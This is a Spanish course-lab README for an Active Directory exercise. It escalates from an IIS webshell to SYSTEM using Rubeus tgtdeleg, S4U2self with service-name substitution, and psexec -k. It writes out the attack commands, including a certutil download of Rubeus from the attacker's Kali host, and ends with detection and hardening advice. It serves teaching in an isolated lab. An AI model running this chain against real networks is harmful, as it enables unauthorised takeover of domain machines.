# S4U2self desde la identidad virtual de IIS

**En la asignatura:** Tema 4.4, ejercicio «S4U2self desde el IIS de WS02». Hazlo primero con las diapositivas;
los scripts siguen los mismos pasos (mismas letras).

## La idea
- Con la identidad por defecto de IIS (`IIS AppPool\Intranet`), el proceso sale a la red **como la cuenta del
  equipo** (`WS02$`).
- `Rubeus tgtdeleg` saca un TGT utilizable de `WS02$` sin privilegios (delegación GSS-API).
- Con el TGT de la máquina, **S4U2self** pide al KDC un ticket «de `Administrador`» para la propia WS02. Se
  cambia el servicio a `cifs/ws02.corp.local` (el nombre del servicio no va cifrado) y `psexec -k` da
  **SYSTEM**. Sin Potato, sin SeImpersonate y sin crackear nada.

## Laboratorio
Instantánea `AD-44`: DC01, WS02 (con la intranet y la webshell `foto.aspx` del Tema 4.3) y Kali.
`Rubeus.exe` (SharpCollection) servido desde Kali.

## Scripts
| Script | Dónde | Pasos | Qué hace |
|---|---|---|---|
| `setup-vulnerable.ps1` | WS02, administrador | B | Grupo de aplicaciones `Intranet` a `ApplicationPoolIdentity` |
| `exploit.sh` | Kali | F, G | `/etc/hosts`, hora, `ticketConverter` y `psexec -k` |
| `cleanup.ps1` | WS02, administrador | Revertir | Vuelve a poner `CORP\svc_web` en el grupo de aplicaciones |

Pasos A, C, D y E, en la webshell (los comandos están en las diapositivas):
`whoami`, `certutil -urlcache -f http://<IP_KALI>/Rubeus.exe C:\Users\Public\r.exe`,
`r.exe tgtdeleg /nowrap`, `r.exe s4u /self /nowrap /impersonateuser:Administrador /altservice:cifs/ws02.corp.local /ticket:<TGT>`.

```bash
./exploit.sh <IP_WS02>          # te pide el ticket en base64 que ha dado Rubeus
```
```powershell
.\cleanup.ps1 -Password '<contraseña de svc_web>'
```

## Defensa
Las cuentas virtuales y de servicio con identidad de máquina en la red son así por diseño: lo que corta la
cadena es no dejar ejecutar código en el servidor web. Vigilar 4769 con S4U2self de una cuenta de equipo para
un administrador; `Administrador` y los administradores del dominio, en *Protected Users* / «la cuenta es
importante y no se puede delegar».
